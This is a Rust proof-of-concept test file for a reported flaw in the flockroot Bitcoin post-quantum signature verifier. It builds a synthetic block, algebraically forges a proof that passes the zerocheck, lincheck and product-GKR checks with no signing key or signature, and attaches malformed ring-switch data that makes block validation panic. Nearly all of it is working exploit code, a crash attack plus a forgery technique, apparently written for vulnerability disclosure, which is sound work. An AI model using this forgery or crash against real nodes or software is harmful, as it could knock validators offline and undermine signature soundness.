//! Standalone PoC for FND-003949:
//! Zero-witness algebraic PIOP forgery triggering unhandled `assert_eq!` panics
//! in locked `starius/flock-secp` (`pcs.rs:1542` and `pcs/ring_switch.rs:2799`),
//! reachable from `validate_flockroot_block` -> `verify_block` -> `verify_batch_inner`
//! -> `verify_ligerito_jagged_union_circuit`.
//!
//! Drop into `tests/poc_zerowit_panic.rs` of `starius/flockroot` at
//! `246f2559e7447f2471f5b0cddfb625232b7ce00d` and run:
//!   cargo test --test poc_zerowit_panic -- --nocapture
//!   cargo test --release --test poc_zerowit_panic -- --nocapture

use bitcoin::{
    Amount, Block, OutPoint, ScriptBuf, Sequence, TxIn, TxOut, Witness, absolute,
    block::{Header, Version as BlockVersion},
    hashes::Hash,
    transaction::{Transaction, Version as TxVersion},
};
use bitcoin_pq_flock::{
    BLOCK_PROOF_PROFILE, BatchProof, BlockStatement, FlockrootBlockProof, LigeritoProfile,
    ShrincsPublicKey, StatefulMetadata,
    block::{
        PrevoutEntry, decode_proof_carrier, encode_proof_carrier, flockroot_script_pubkey,
        key_spend_sighash, roundtrip_block, sign_bip340, validate_flockroot_block,
    },
    circuit_graph::CircuitGraph,
    protocol::PublicAuthorization,
    recoverable::{derive_key_pair, raw_opening_from_signed, recover_public_opening},
    shrincs::{FLOCKROOT_SHRINCS_CONTEXT, SignatureMetadata},
    trace::{CommittedTaprootOpening, build_stateful_committed_trace},
    verify_block, wire,
};
use flock_core::{
    challenger::{Challenger, FsChallenger},
    circuit::{CellSlot, WiringProof},
    field::F128,
    lincheck::{
        LincheckCircuit, LincheckProof, build_quirky_eq_table, eq_prefix_sum, eq_prefix_weight,
        union_comb_partial,
    },
    pcs::{
        BatchOpeningProofJaggedLigerito, Commitment, PcsParams,
        jagged::JaggedAssistProof,
        ligerito::{FinalProof, LigeritoProof, RecursiveProof},
        ring_switch::RingSwitchProof,
    },
    product_gkr::{BatchedLayerProof, ProductGkrBatchedProof},
    proof::{BooleanPiopProof, R1csProofCircuitLigerito},
    union::UnionInstance,
    zerocheck::{K_SKIP, ZerocheckProof, univariate_skip::build_eq},
};
use secp256k1::{PublicKey, Secp256k1, SecretKey};
use std::time::Instant;

fn s_id_eval(mu: usize, rho: &[F128]) -> F128 {
    let mut acc = F128::ZERO;
    for (i, &r) in rho.iter().enumerate().take(mu) {
        let basis_i = if i < 64 {
            F128::new(1u64 << i, 0)
        } else {
            F128::new(0, 1u64 << (i - 64))
        };
        acc += basis_i * r;
    }
    acc
}

fn synthetic_block_and_statement() -> (Block, Vec<Vec<PrevoutEntry>>, BlockStatement, Transaction) {
    let secp = Secp256k1::new();
    let mut secret_bytes = [0u8; 32];
    secret_bytes[31] = 7;
    let mut secret = SecretKey::from_byte_array(secret_bytes).unwrap();
    let public = PublicKey::from_secret_key(&secp, &secret);
    if public.x_only_public_key().1 == secp256k1::Parity::Odd {
        secret = secret.negate();
    }
    let tweak = [0x11u8; 32];
    let keys = derive_key_pair(secret.secret_bytes(), tweak).unwrap();

    let prevout = TxOut {
        value: Amount::from_sat(100_000),
        script_pubkey: flockroot_script_pubkey(&keys.output_key),
    };
    let mut tx = Transaction {
        version: TxVersion::TWO,
        lock_time: absolute::LockTime::ZERO,
        input: vec![TxIn {
            previous_output: OutPoint::new(bitcoin::Txid::from_byte_array([0x22; 32]), 0),
            script_sig: ScriptBuf::new(),
            sequence: Sequence::ZERO,
            witness: Witness::new(),
        }],
        output: vec![TxOut {
            value: Amount::from_sat(99_000),
            script_pubkey: ScriptBuf::from_bytes(vec![0x51]),
        }],
    };
    let message = key_spend_sighash(&tx, 0, std::slice::from_ref(&prevout), &keys.signed_tweak)
        .expect("compute sighash");
    let sig = sign_bip340(&keys.output_secret.secret_bytes(), &message).expect("sign BIP-340");
    let payload = [sig.as_slice(), keys.signed_tweak.as_slice()].concat();
    tx.input[0].witness = Witness::from_slice(&[payload]);

    let statement = BlockStatement {
        output_key: keys.output_key,
        message,
        signed_tweak: keys.signed_tweak,
    };
    let prevouts = vec![vec![PrevoutEntry { output: prevout }]];

    let dummy_block = Block {
        header: Header {
            version: BlockVersion::TWO,
            prev_blockhash: bitcoin::BlockHash::all_zeros(),
            merkle_root: bitcoin::TxMerkleNode::all_zeros(),
            time: 1_700_000_000,
            bits: bitcoin::CompactTarget::from_consensus(0x207f_ffff),
            nonce: 0,
        },
        txdata: Vec::new(),
    };
    (dummy_block, prevouts, statement, tx)
}

fn finalize_block_with_carrier(mut tx: Transaction, proof: &FlockrootBlockProof) -> (Block, usize) {
    let carrier = encode_proof_carrier(proof).expect("encode proof carrier");
    let carrier_len = carrier.len();
    // Verify canonical roundtrip of the carrier decoder itself.
    let _decoded = decode_proof_carrier(&carrier).expect("decode_proof_carrier must accept");
    tx.input[0].witness.push(&carrier);

    let coinbase = Transaction {
        version: TxVersion::TWO,
        lock_time: absolute::LockTime::ZERO,
        input: vec![TxIn {
            previous_output: OutPoint::null(),
            script_sig: ScriptBuf::from_bytes(vec![0x01, 0x01]),
            sequence: Sequence::MAX,
            witness: Witness::from_slice(&[[0u8; 32]]),
        }],
        output: vec![TxOut {
            value: Amount::from_sat(50_000_000),
            script_pubkey: ScriptBuf::from_bytes(vec![0x51]),
        }],
    };
    let mut block = Block {
        header: Header {
            version: BlockVersion::TWO,
            prev_blockhash: bitcoin::BlockHash::all_zeros(),
            merkle_root: bitcoin::TxMerkleNode::all_zeros(),
            time: 1_700_000_000,
            bits: bitcoin::CompactTarget::from_consensus(0x207f_ffff),
            nonce: 0,
        },
        txdata: vec![coinbase, tx],
    };
    let witness_root = block.witness_root().expect("witness root");
    let commitment = Block::compute_witness_commitment(&witness_root, &[0u8; 32]);
    let mut commit_script = vec![0x6a, 0x24, 0xaa, 0x21, 0xa9, 0xed];
    commit_script.extend_from_slice(commitment.as_byte_array());
    block.txdata[0].output.push(TxOut {
        value: Amount::ZERO,
        script_pubkey: ScriptBuf::from_bytes(commit_script),
    });
    block.header.merkle_root = block.compute_merkle_root().expect("merkle root");
    let target = block.header.target();
    for nonce in 0..=u32::MAX {
        block.header.nonce = nonce;
        if target.is_met_by(block.header.block_hash()) {
            break;
        }
    }
    let block = roundtrip_block(&block).expect("roundtrip bitcoin block");
    (block, carrier_len)
}

/// Algebraically forge a complete `FlockrootBlockProof` that passes all of
/// `verify_union_piops` (zerocheck, union lincheck, product-GKR, and wiring
/// gather recombination) using ZERO SHRINCS secret key and ZERO SHRINCS
/// signature, then attach the caller-chosen malformed `ring_switches` vector.
fn forge_zero_witness_block_proof(
    statement: &BlockStatement,
    profile: LigeritoProfile,
    ring_switches: Vec<RingSwitchProof>,
) -> (
    FlockrootBlockProof,
    usize,
    std::time::Duration,
    std::time::Duration,
) {
    let started = Instant::now();

    // 1. Recover public Taproot opening from the BlockStatement (public data only).
    let opening = recover_public_opening(statement.output_key, statement.signed_tweak)
        .expect("recover public opening");
    let (internal_key, tap_tweak) =
        raw_opening_from_signed(&opening.effective_internal_key, statement.signed_tweak);

    // 2. Choose minimal valid-format stateful metadata with zero SHRINCS witness:
    //    `[0x55; 16]` has Hamming weight 64 == WOTS_C_CONSTANT_SUM.
    let meta = StatefulMetadata {
        leaf_index: 0,
        counter: 0,
        leaf_depth: 1,
        grind_digest: [0x55; 16],
    };
    let sig_meta = SignatureMetadata::Stateful(meta.clone());
    let tap_path_order: Vec<u8> = Vec::new();

    // 3. Build the exact public CircuitGraph / UnionInstance that `verify_batch_inner` builds.
    let synthetic_key = ShrincsPublicKey {
        pk_seed: [0; 16],
        sl_root: [0; 16],
        sf_root: [0; 16],
    };
    let trace = build_stateful_committed_trace(
        &synthetic_key,
        CommittedTaprootOpening {
            internal_key: &internal_key,
            tap_tweak: &tap_tweak,
            tap_path: &[],
            tap_path_order: &tap_path_order,
            bind_tap_tweak: true,
        },
        FLOCKROOT_SHRINCS_CONTEXT,
        &statement.message,
        None,
        Some(&meta),
    )
    .expect("build public trace");
    let compression_count = trace.compressions.len();
    let graph = CircuitGraph::compile_streaming(std::iter::once(Ok(trace)), compression_count)
        .expect("compile public circuit graph")
        .into_verifier()
        .expect("into_verifier");
    let union = UnionInstance::new(&graph.registry, graph.counts.clone());
    let pcs_params = PcsParams {
        m: union.dense_m(),
        log_inv_rate: profile.log_inv_rate(),
        log_batch_size: 6,
        profile,
        num_lanes: union.commit_lanes(6),
        merkle_hash: Default::default(),
    };
    let commitment = Commitment {
        root: [0u8; 32],
        params: pcs_params.clone(),
    };

    // 4. Mirror `verify_batch_inner`'s FsChallenger initialization & public batch binding.
    let piop_started = Instant::now();
    let mut ch = FsChallenger::new(b"flockroot-shrincs-circuit-v2");
    ch.observe_label(b"flockroot-public-batch-v0");
    ch.observe_label(b"flockroot-committed-keys-v4");
    ch.observe_bytes(&1u64.to_le_bytes());
    ch.observe_bytes(&internal_key);
    ch.observe_bytes(&tap_tweak);
    ch.observe_bytes(&(tap_path_order.len() as u64).to_le_bytes());
    ch.observe_bytes(&tap_path_order);
    ch.observe_bytes(&(statement.message.len() as u64).to_le_bytes());
    ch.observe_bytes(&statement.message);
    ch.observe_bytes(&[0u8]);
    ch.observe_bytes(&meta.leaf_index.to_be_bytes());
    ch.observe_bytes(&[meta.leaf_depth]);
    ch.observe_bytes(&meta.grind_digest);

    // 5. Mirror `union.bind_statement_circuit`.
    union.bind_statement_circuit(&mut ch, &commitment, &graph.circuit.digest(), &graph.public);

    // 6. Forge passing Zerocheck transcript (all zeros satisfy every check identically).
    let m_bool = union.m_bool();
    let n_mlv = m_bool - K_SKIP;
    let zerocheck = ZerocheckProof {
        round1_ab: vec![F128::ZERO; 1 << K_SKIP],
        round1_c: vec![F128::ZERO; 1 << K_SKIP],
        multilinear_rounds: vec![(F128::ZERO, F128::ZERO); n_mlv],
        final_a_eval: F128::ZERO,
        final_b_eval: F128::ZERO,
        final_c_eval: F128::ZERO,
    };
    let zc_claim = flock_core::zerocheck::verify(m_bool, &zerocheck, &mut ch)
        .expect("forged zerocheck must verify");
    let x_ab = union.x_ab_from_mlv(zc_claim.z, &zc_claim.mlv_challenges);

    // 7. Forge passing Union Lincheck transcript in 1 field inversion.
    let circuits: Vec<&dyn LincheckCircuit> = graph
        .r1cs
        .iter()
        .map(|r| r.csc_lincheck_circuit() as &dyn LincheckCircuit)
        .collect();
    let nu = union.n_log();
    let col_vars = m_bool - nu;
    let inner_rest_len = col_vars - K_SKIP;
    let n_skip = 1usize << K_SKIP;

    ch.observe_label(b"flock-lincheck-v0");
    let alpha_lc = ch.sample_f128();
    let mut combs: Vec<Vec<F128>> = union
        .registry()
        .boolean_types()
        .iter()
        .zip(union.registry().slots())
        .zip(&circuits)
        .map(|((ty, slot), circuit)| {
            let inner = ty.k_log - K_SKIP;
            let eq_inner = build_quirky_eq_table(x_ab.z_skip, &x_ab.x_inner_rest[..inner], K_SKIP);
            let mut comb = circuit.fold_alpha_batched(alpha_lc, &eq_inner);
            if slot.prefix_bits > 0 {
                let w_t = eq_prefix_weight(&x_ab.x_inner_rest[inner..], slot.prefix);
                for v in &mut comb {
                    *v *= w_t;
                }
            }
            comb
        })
        .collect();
    let mut target = alpha_lc * zc_claim.a_eval + zc_claim.b_eval;
    for ((circuit, comb), &n_t) in circuits.iter().zip(&mut combs).zip(union.counts()) {
        if let Some(col) = circuit.const_pin_col() {
            let beta = ch.sample_f128();
            comb[col] += beta;
            target += beta * eq_prefix_sum(&x_ab.x_outer, n_t);
        }
    }
    let lc_rounds = vec![(F128::ZERO, F128::ZERO); inner_rest_len];
    let mut running = target;
    let mut r_rounds = Vec::with_capacity(inner_rest_len);
    for &(e1, einf) in &lc_rounds {
        ch.observe_f128(e1);
        ch.observe_f128(einf);
        let r = ch.sample_f128();
        let e0 = running + e1;
        let c1 = e0 + e1 + einf;
        running = einf * r * r + c1 * r + e0;
        r_rounds.push(r);
    }
    let mut rr = r_rounds;
    rr.reverse();
    let comb_partial = union_comb_partial(union.registry(), &combs, &rr, K_SKIP);
    let pivot = comb_partial
        .iter()
        .position(|&v| v != F128::ZERO)
        .expect("nonzero comb_partial entry");
    let mut z_partial = vec![F128::ZERO; n_skip];
    z_partial[pivot] = running * comb_partial[pivot].inv();
    ch.observe_f128_slice(&z_partial);
    let _r_inner_skip = ch.sample_f128();

    let lincheck = LincheckProof {
        rounds: lc_rounds,
        z_partial,
    };

    // 8. Forge passing Product-GKR + Wiring Gather transcript.
    let cells = graph.circuit.cells();
    let mu = cells.mu();
    let cell_nu = cells.nu();
    ch.observe_label(b"flock-product-gkr-batched-v0");
    let alpha_gkr = ch.sample_f128();
    let beta_gkr = ch.sample_f128();
    let top_lhs = F128::ZERO;
    let top_rhs = F128::ZERO;
    ch.observe_f128(top_lhs);
    ch.observe_f128(top_rhs);

    let mut claim_l = top_lhs;
    let mut claim_r = top_rhs;
    let mut r_pt: Vec<F128> = Vec::new();
    let mut layers = Vec::with_capacity(mu);

    for k in 0..mu {
        let lambda = ch.sample_f128();
        let mut c_run = claim_l + lambda * claim_r;
        let rounds = vec![(F128::ZERO, F128::ZERO); k];
        let mut r_prime = Vec::with_capacity(k + 1);
        for i in 0..k {
            let (g1, g_inf) = rounds[i];
            let r_eq = r_pt[i];
            let g0 = (c_run + r_eq * g1) * (F128::ONE + r_eq).inv();
            ch.observe_f128(g1);
            ch.observe_f128(g_inf);
            let rho = ch.sample_f128();
            r_prime.push(rho);
            let one_plus_rho = F128::ONE + rho;
            c_run = g0 * one_plus_rho + g1 * rho + g_inf * rho * one_plus_rho;
        }

        let (vl0, vl1, vr0, vr1) = if k + 1 < mu {
            (F128::ZERO, F128::ZERO, F128::ZERO, F128::ZERO)
        } else {
            // Final layer: enforce `claim_l(c_k) + claim_r(c_k) == alpha * (s_id(c_k) + s_sigma(c_k))`
            // identically as an affine function of `c_k`, AND `vl0*vl1 + lambda*vr0*vr1 == c_run`.
            let mut pt0 = r_prime.clone();
            pt0.push(F128::ZERO);
            let mut pt1 = r_prime.clone();
            pt1.push(F128::ONE);
            let d0 = alpha_gkr * (s_id_eval(mu, &pt0) + graph.circuit.sigma_eval(&pt0));
            let d1 = alpha_gkr * (s_id_eval(mu, &pt1) + graph.circuit.sigma_eval(&pt1));

            let (vl0, vl1) = if d0 != F128::ZERO && lambda != F128::ZERO {
                let vl0 = F128::ZERO;
                let vl1 = d1 + c_run * (lambda * d0).inv();
                (vl0, vl1)
            } else {
                let vl0 = F128::ONE;
                let coeff = (F128::ONE + lambda) * vl0 + lambda * d0;
                let rhs = c_run + lambda * (vl0 + d0) * d1;
                (vl0, rhs * coeff.inv())
            };
            (vl0, vl1, vl0 + d0, vl1 + d1)
        };

        for v in [vl0, vl1, vr0, vr1] {
            ch.observe_f128(v);
        }
        assert_eq!(c_run, vl0 * vl1 + lambda * (vr0 * vr1));
        let c_k = ch.sample_f128();
        let one_plus_c = F128::ONE + c_k;
        claim_l = one_plus_c * vl0 + c_k * vl1;
        claim_r = one_plus_c * vr0 + c_k * vr1;
        r_prime.push(c_k);
        r_pt = r_prime;
        layers.push(BatchedLayerProof {
            rounds,
            vl0,
            vl1,
            vr0,
            vr1,
        });
    }

    let s_id_rho = s_id_eval(mu, &r_pt);
    let s_sigma_rho = graph.circuit.sigma_eval(&r_pt);
    let f_eval = claim_l + alpha_gkr * s_id_rho + beta_gkr;
    let g_eval = claim_r + alpha_gkr * s_sigma_rho + beta_gkr;
    assert_eq!(f_eval, g_eval, "f_eval must equal g_eval by construction");

    let gkr = ProductGkrBatchedProof {
        top_lhs,
        top_rhs,
        layers,
        f_eval,
        g_eval,
        s_sigma_eval: s_sigma_rho,
    };

    // Compute public slot contribution and solve 1 linear equation for gather[gate_pivot].
    let eq_row = build_eq(&r_pt[..cell_nu]);
    let eq_slot = build_eq(&r_pt[cell_nu..]);
    let mut public_acc = F128::ZERO;
    for (iota, slot) in cells.slots().iter().enumerate() {
        if let CellSlot::Public { s } = *slot {
            let base = s << cell_nu;
            let hi = ((base + (1usize << cell_nu)).min(graph.public.len())).saturating_sub(base);
            let mut slot_eval = F128::ZERO;
            for j in 0..hi {
                slot_eval += eq_row[j] * graph.public[base + j];
            }
            public_acc += eq_slot[iota] * slot_eval;
        }
    }
    let gate_pivot = (0..cells.num_gate_slots())
        .find(|&iota| eq_slot[iota] != F128::ZERO)
        .expect("nonzero gate eq_slot entry");
    let mut gather = vec![F128::ZERO; cells.num_gate_slots()];
    gather[gate_pivot] = (f_eval + public_acc) * eq_slot[gate_pivot].inv();

    let wiring = WiringProof { gkr, gather };

    // 9. Attach dummy Ligerito + malformed `ring_switches` vector.
    let pcs_open = BatchOpeningProofJaggedLigerito {
        ring_switches,
        virtual_open_rounds: Vec::new(),
        f_eval: F128::ZERO,
        ligerito: LigeritoProof {
            initial_root: [0u8; 32],
            initial_proof: RecursiveProof {
                opened_rows: Vec::new(),
                merkle_proof: Vec::new(),
            },
            recursive_roots: Vec::new(),
            recursive_proofs: Vec::new(),
            final_proof: FinalProof {
                yr: Vec::new(),
                opened_rows: Vec::new(),
                merkle_proof: Vec::new(),
            },
            sumcheck_transcript: Vec::new(),
            grinding_nonces: Vec::new(),
            ood_values: Vec::new(),
            fold_grinding_nonces: Vec::new(),
        },
        b_tilde: Vec::new(),
        jagged_assist: JaggedAssistProof {
            beta: F128::ZERO,
            rounds: Vec::new(),
        },
    };

    let batch_proof = BatchProof {
        version: 9, // BatchMode::CommittedKey
        metadata: vec![sig_meta],
        compression_count: compression_count as u32,
        commitment,
        proof: R1csProofCircuitLigerito {
            boolean: Some(BooleanPiopProof {
                zerocheck,
                lincheck,
            }),
            element: None,
            wiring,
            pcs_open,
        },
    };
    let batch_wire_bytes = wire::encode(&batch_proof).expect("canonical batch wire encode");
    let _rt: BatchProof = wire::decode(&batch_wire_bytes).expect("canonical batch wire decode");

    let block_proof = FlockrootBlockProof {
        version: 11,
        profile,
        authorizations: vec![PublicAuthorization { tap_path_order }],
        shrincs_proofs: vec![batch_proof],
    };
    let block_wire_bytes = wire::encode(&block_proof).expect("canonical block wire encode");
    let _rt_blk: FlockrootBlockProof =
        wire::decode(&block_wire_bytes).expect("canonical block wire decode");

    let piop_elapsed = piop_started.elapsed();
    let elapsed = started.elapsed();
    (block_proof, batch_wire_bytes.len(), elapsed, piop_elapsed)
}

fn panic_payload_to_string(payload: Box<dyn std::any::Any + Send>) -> String {
    if let Some(s) = payload.downcast_ref::<&str>() {
        (*s).to_string()
    } else if let Some(s) = payload.downcast_ref::<String>() {
        s.clone()
    } else {
        "<non-string panic payload>".to_string()
    }
}

#[test]
fn poc_crash_1_pcs_rs_1542_empty_ring_switches() {
    let (_, prevouts, statement, tx) = synthetic_block_and_statement();
    let (proof, batch_bytes, forge_time, piop_time) =
        forge_zero_witness_block_proof(&statement, BLOCK_PROOF_PROFILE, Vec::new());
    let (block, carrier_bytes) = finalize_block_with_carrier(tx, &proof);

    eprintln!(
        "[Crash #1 — pcs.rs:1542] total={:.3} ms (PIOP forge={:.3} ms) | BatchProof={} B | carrier={} B | ring_switches.len()=0",
        forge_time.as_secs_f64() * 1e3,
        piop_time.as_secs_f64() * 1e3,
        batch_bytes,
        carrier_bytes,
    );

    // 1. Direct `verify_block` panics at pcs.rs:1542.
    let res_vb = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        verify_block(&[statement], &proof)
    }));
    let msg_vb = panic_payload_to_string(res_vb.expect_err("verify_block must panic"));
    eprintln!("[Crash #1] verify_block panic: {msg_vb}");
    assert!(
        msg_vb.contains("left: 0") && msg_vb.contains("right: 2"),
        "unexpected panic message: {msg_vb}"
    );

    // 2. Full `validate_flockroot_block` (including decode_proof_carrier) panics at pcs.rs:1542.
    let res_blk = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        validate_flockroot_block(&block, &prevouts)
    }));
    let msg_blk = panic_payload_to_string(res_blk.expect_err("validate_flockroot_block must panic"));
    eprintln!("[Crash #1] validate_flockroot_block panic: {msg_blk}");
    assert!(
        msg_blk.contains("left: 0") && msg_blk.contains("right: 2"),
        "unexpected panic message: {msg_blk}"
    );
}

#[test]
fn poc_crash_2_ring_switch_rs_2799_empty_s_hat_v() {
    let (_, prevouts, statement, tx) = synthetic_block_and_statement();
    let ring_switches = vec![
        RingSwitchProof {
            s_hat_v: Vec::new(),
        },
        RingSwitchProof {
            s_hat_v: Vec::new(),
        },
    ];
    let (proof, batch_bytes, forge_time, piop_time) =
        forge_zero_witness_block_proof(&statement, BLOCK_PROOF_PROFILE, ring_switches);
    let (block, carrier_bytes) = finalize_block_with_carrier(tx, &proof);

    eprintln!(
        "[Crash #2 — ring_switch.rs:2799] total={:.3} ms (PIOP forge={:.3} ms) | BatchProof={} B | carrier={} B | ring_switches.len()=2, s_hat_v.len()=0",
        forge_time.as_secs_f64() * 1e3,
        piop_time.as_secs_f64() * 1e3,
        batch_bytes,
        carrier_bytes,
    );

    // 1. Direct `verify_block` panics at pcs/ring_switch.rs:2799.
    let res_vb = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        verify_block(&[statement], &proof)
    }));
    let msg_vb = panic_payload_to_string(res_vb.expect_err("verify_block must panic"));
    eprintln!("[Crash #2] verify_block panic: {msg_vb}");
    assert!(
        msg_vb.contains("left: 0") && msg_vb.contains("right: 128"),
        "unexpected panic message: {msg_vb}"
    );

    // 2. Full `validate_flockroot_block` (including decode_proof_carrier) panics at ring_switch.rs:2799.
    let res_blk = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        validate_flockroot_block(&block, &prevouts)
    }));
    let msg_blk = panic_payload_to_string(res_blk.expect_err("validate_flockroot_block must panic"));
    eprintln!("[Crash #2] validate_flockroot_block panic: {msg_blk}");
    assert!(
        msg_blk.contains("left: 0") && msg_blk.contains("right: 128"),
        "unexpected panic message: {msg_blk}"
    );
}
